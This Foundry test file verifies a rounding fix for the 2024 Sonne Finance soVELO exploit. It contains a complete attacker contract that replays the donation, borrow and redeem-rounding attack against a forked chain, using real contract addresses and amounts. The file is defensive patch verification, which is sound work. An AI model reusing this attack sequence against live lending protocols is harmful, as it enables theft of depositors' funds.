// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Sonne Finance (May 2024) soVELO donation / redeem-rounding exploit.
//
// The fix (patch/fix.diff): CToken.redeemFresh() rounds
// `redeemTokens = redeemAmountIn / exchangeRate` UP whenever the division truncates (the
// round-up upstream Venus added to `_redeemFresh`), so a redeemUnderlying() can never pay out
// more VELO than the burned soVELO are worth.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/contracts/CToken.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode. It is etched over soVELO 0xe3b81318…
// (a CErc20Immutable, so the market itself holds the code).
//
// Run offline: _shared/run_poc.sh 2024-05-Sonne_exp --match-path test/Sonne_patch.sol -vv

interface IERC20S {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface ICTokenS {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function mint(uint256) external returns (uint256);
    function redeem(uint256) external returns (uint256);
    function redeemUnderlying(uint256) external returns (uint256);
    function borrow(uint256) external returns (uint256);
    function exchangeRateCurrent() external returns (uint256);
}

interface IComptrollerS {
    function enterMarkets(address[] calldata) external returns (uint256[] memory);
}

interface ITimelockS {
    function execute(address target, uint256 value, bytes calldata data, bytes32 predecessor, bytes32 salt)
        external
        payable;
}

interface IVeloPairS {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

ICTokenS constant soVELO = ICTokenS(0xe3b81318B1b6776F0877c3770AfDdFf97b9f5fE5);
ICTokenS constant soUSDC = ICTokenS(0xEC8FEa79026FfEd168cCf5C627c7f486D77b765F);
IComptrollerS constant UNITROLLER = IComptrollerS(0x60CF091cD3f50420d50fD7f707414d0DF4751C58);
IERC20S constant VELO = IERC20S(0x9560e827aF36c94D2Ac33a39bCE1Fe78631088Db);
IERC20S constant USDC = IERC20S(0x7F5c764cBc14f9669B88837ca1490cCa17c31607);
IVeloPairS constant PAIR = IVeloPairS(0x8134A2fDC127549480865fB8E5A9E8A8a95a54c5); // vAMM-USDC/VELO
ITimelockS constant TIMELOCK = ITimelockS(0x37fF10390F22fABDc2137E428A6E6965960D60b6);

/// The five queued proposals that configure and list soVELO (test/Sonne_exp.sol, verbatim).
/// The timelock grants EXECUTOR_ROLE to address(0), so anyone can execute them.
function executeListingProposals() {
    TIMELOCK.execute(
        address(soVELO),
        0,
        hex"fca7820b0000000000000000000000000000000000000000000000000429d069189e0000",
        bytes32(0),
        0x476d385370ae53ff1c1003ab3ce694f2c75ebe40422b0ba11def4846668bc84c
    );
    TIMELOCK.execute(
        address(soVELO),
        0,
        hex"f2b3abbd0000000000000000000000007320bd5fa56f8a7ea959a425f0c0b8cac56f741e",
        bytes32(0),
        0xa57973a3d5a5d99d454c54117d7d30a57a8aca089891f505f120174216edaf42
    );
    TIMELOCK.execute(
        address(UNITROLLER),
        0,
        hex"55ee1fe100000000000000000000000022c7e5ce392bc951f63b68a8020b121a8e1c0fea",
        bytes32(0),
        0x42408274449fd7829d7fb6abe2e89a618a853acf68d1553b2f6b8b671ac443fd
    );
    TIMELOCK.execute(
        address(UNITROLLER),
        0,
        hex"a76b3fda000000000000000000000000e3b81318b1b6776f0877c3770afddff97b9f5fe5",
        bytes32(0),
        0xb02c80e66eae74aef841e5d998aef03d201de66590950b6353e9a28b289c8c8b
    );
    TIMELOCK.execute(
        address(UNITROLLER),
        0,
        hex"e4028eee000000000000000000000000e3b81318b1b6776f0877c3770afddff97b9f5fe500000000000000000000000000000000000000000000000004db732547630000",
        bytes32(0),
        0xe50459992a5c9678d53efbffbf6b95687111e5789dada996e41fea2986077bed
    );
}

/// The DeFiHackLabs attack from test/Sonne_exp.sol (same calls, same amounts), moved into its
/// own contract so it can run against both versions.
contract SonneAttacker {
    function attack() external {
        executeListingProposals();
        VELO.approve(address(soVELO), type(uint256).max);
        PAIR.swap(0, 35_469_150_965_253_049_864_450_449, address(this), hex"01");
    }

    function hook(address, uint256, uint256 amount1, bytes calldata) external {
        soVELO.mint(400_000_001); // 2 wei of soVELO
        VELO.transfer(address(soVELO), VELO.balanceOf(address(this))); // donation
        uint256 veloInMarket = VELO.balanceOf(address(soVELO));

        address[] memory markets = new address[](2);
        markets[0] = address(soUSDC);
        markets[1] = address(soVELO);
        UNITROLLER.enterMarkets(markets);
        soUSDC.borrow(768_947_220_961);

        soVELO.redeemUnderlying(veloInMarket - 1);

        VELO.transfer(address(PAIR), amount1 - 1);
        USDC.transfer(address(PAIR), 44_656_863_632);
    }
}

contract SonnePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe3b81318b1b6776f0877c3770afddff97b9f5fe5.hex";
    uint256 constant INSUFFICIENT_LIQUIDITY = 4; // ComptrollerErrorReporter.Error

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8550", 120_062_493 - 1);
        vm.label(address(soVELO), "soVELO");
        vm.label(address(soUSDC), "soUSDC");
    }

    function _applyPatch() internal {
        vm.etch(address(soVELO), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (SonneAttacker a) {
        a = new SonneAttacker{salt: keccak256("Sonne patch test")}();
        vm.label(address(a), "SonneAttacker");
    }

    /// Control: on the original code the attacker keeps the 768,947 USDC borrow (724,290 USDC
    /// after the flash-swap fee) and gets the VELO donation back for 1 of its 2 soVELO.
    function test_vulnerable_exploitDrainsSoUSDC() public {
        uint256 cashBefore = USDC.balanceOf(address(soUSDC));
        SonneAttacker a = _deployAttacker();
        a.attack();

        emit log_named_decimal_uint("vulnerable: soUSDC cash before", cashBefore, 6);
        emit log_named_decimal_uint("vulnerable: soUSDC cash after", USDC.balanceOf(address(soUSDC)), 6);
        emit log_named_decimal_uint("vulnerable: attacker USDC profit", USDC.balanceOf(address(a)), 6);
        emit log_named_uint("vulnerable: attacker soVELO left", soVELO.balanceOf(address(a)));
        emit log_named_decimal_uint("vulnerable: VELO left in soVELO", VELO.balanceOf(address(soVELO)), 18);

        assertEq(cashBefore - USDC.balanceOf(address(soUSDC)), 768_947_220_961, "soUSDC lent 768,947 USDC");
        assertEq(USDC.balanceOf(address(a)), 724_290_357_329, "attacker keeps 724,290.357329 USDC");
        assertEq(soVELO.balanceOf(address(a)), 1, "the donation came back for 1 of 2 soVELO");
        assertEq(VELO.balanceOf(address(soVELO)), 1, "the donation left soVELO");
    }

    /// The patched contract: the same attack reverts as a whole (the redeem now costs both
    /// soVELO, which the comptroller refuses while the USDC borrow is open), and soUSDC loses
    /// nothing.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 cashBefore = USDC.balanceOf(address(soUSDC));
        SonneAttacker a = _deployAttacker();

        vm.expectRevert(abi.encodeWithSignature("RedeemComptrollerRejection(uint256)", INSUFFICIENT_LIQUIDITY));
        a.attack();

        emit log_named_decimal_uint("patched: soUSDC cash after", USDC.balanceOf(address(soUSDC)), 6);
        assertEq(USDC.balanceOf(address(soUSDC)), cashBefore, "soUSDC keeps its USDC");
        assertEq(USDC.balanceOf(address(a)), 0, "attacker got no USDC");
        assertEq(soVELO.balanceOf(address(a)), 0, "attacker holds no soVELO");
        assertEq(soVELO.totalSupply(), 0, "soVELO untouched");
    }

    /// Same patched code, the Sonne part of the attack only (the donation funded with dealt
    /// VELO, no flash swap): the USDC borrow still goes through against the donated VELO, but
    /// the redeem that used to burn 1 soVELO now costs both and is rejected, so the donation
    /// stays in soVELO backing the debt.
    function test_patched_redeemOfDonationRejected() public {
        _applyPatch();
        executeListingProposals();
        address attacker = makeAddr("attacker");
        uint256 donation = 35_469_150_965_253_049_464_450_448;
        deal(address(VELO), attacker, 400_000_001 + donation);

        vm.startPrank(attacker);
        VELO.approve(address(soVELO), type(uint256).max);
        soVELO.mint(400_000_001);
        assertEq(soVELO.balanceOf(attacker), 2, "2 wei of soVELO");
        VELO.transfer(address(soVELO), donation);
        uint256 veloInMarket = VELO.balanceOf(address(soVELO));
        address[] memory markets = new address[](2);
        markets[0] = address(soUSDC);
        markets[1] = address(soVELO);
        UNITROLLER.enterMarkets(markets);
        soUSDC.borrow(768_947_220_961);
        assertEq(USDC.balanceOf(attacker), 768_947_220_961, "borrow against the donation still works");

        vm.expectRevert(abi.encodeWithSignature("RedeemComptrollerRejection(uint256)", INSUFFICIENT_LIQUIDITY));
        soVELO.redeemUnderlying(veloInMarket - 1);
        vm.stopPrank();

        assertEq(soVELO.balanceOf(attacker), 2, "no soVELO burned");
        assertEq(VELO.balanceOf(attacker), 0, "no VELO returned");
        assertEq(VELO.balanceOf(address(soVELO)), veloInMarket, "donation stays as collateral");
    }

    /// The patch keeps supply/redeem working for honest users. After governance lists soVELO,
    /// alice supplies 1,000 VELO; bob's 0.333 VELO transfer makes the exchange rate non-round,
    /// so redeemUnderlying has to round: it pays exactly the amount asked and burns
    /// ceil(amount / exchangeRate) soVELO (the original code burned one less). The whole
    /// position can still be withdrawn.
    function test_patched_honestMintAndRedeem() public {
        _applyPatch();
        executeListingProposals();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(VELO), alice, 1_000e18);
        deal(address(VELO), bob, 1e18);

        vm.startPrank(alice);
        VELO.approve(address(soVELO), type(uint256).max);
        assertEq(soVELO.mint(1_000e18), 0, "mint ok");
        vm.stopPrank();
        uint256 shares = soVELO.balanceOf(alice);
        vm.prank(bob);
        VELO.transfer(address(soVELO), 0.333e18);
        uint256 rate = soVELO.exchangeRateCurrent();
        emit log_named_uint("patched: alice soVELO", shares);
        emit log_named_uint("patched: exchange rate", rate);

        uint256 amount = 123_456_789_012_345_678_901; // 123.45... VELO
        vm.prank(alice);
        assertEq(soVELO.redeemUnderlying(amount), 0, "redeemUnderlying ok");
        uint256 burned = shares - soVELO.balanceOf(alice);
        emit log_named_uint("patched: soVELO burned for 123.45 VELO", burned);
        emit log_named_uint("patched: original code would burn", amount * 1e18 / rate);
        assertEq(VELO.balanceOf(alice), amount, "paid exactly the amount asked");
        assertEq(burned, amount * 1e18 / rate + 1, "burned = the truncated share count + 1 (rounded up)");
        assertGe(burned * rate / 1e18, amount, "burned soVELO cover the payout");

        uint256 rest = soVELO.balanceOf(alice);
        vm.prank(alice);
        assertEq(soVELO.redeem(rest), 0, "redeeming the rest ok");
        assertEq(soVELO.balanceOf(alice), 0, "position fully closed");
        emit log_named_decimal_uint("patched: alice VELO back in total", VELO.balanceOf(alice), 18);
        assertGt(VELO.balanceOf(alice), 1_000e18, "alice gets her deposit back plus the 0.333 VELO");
    }
}
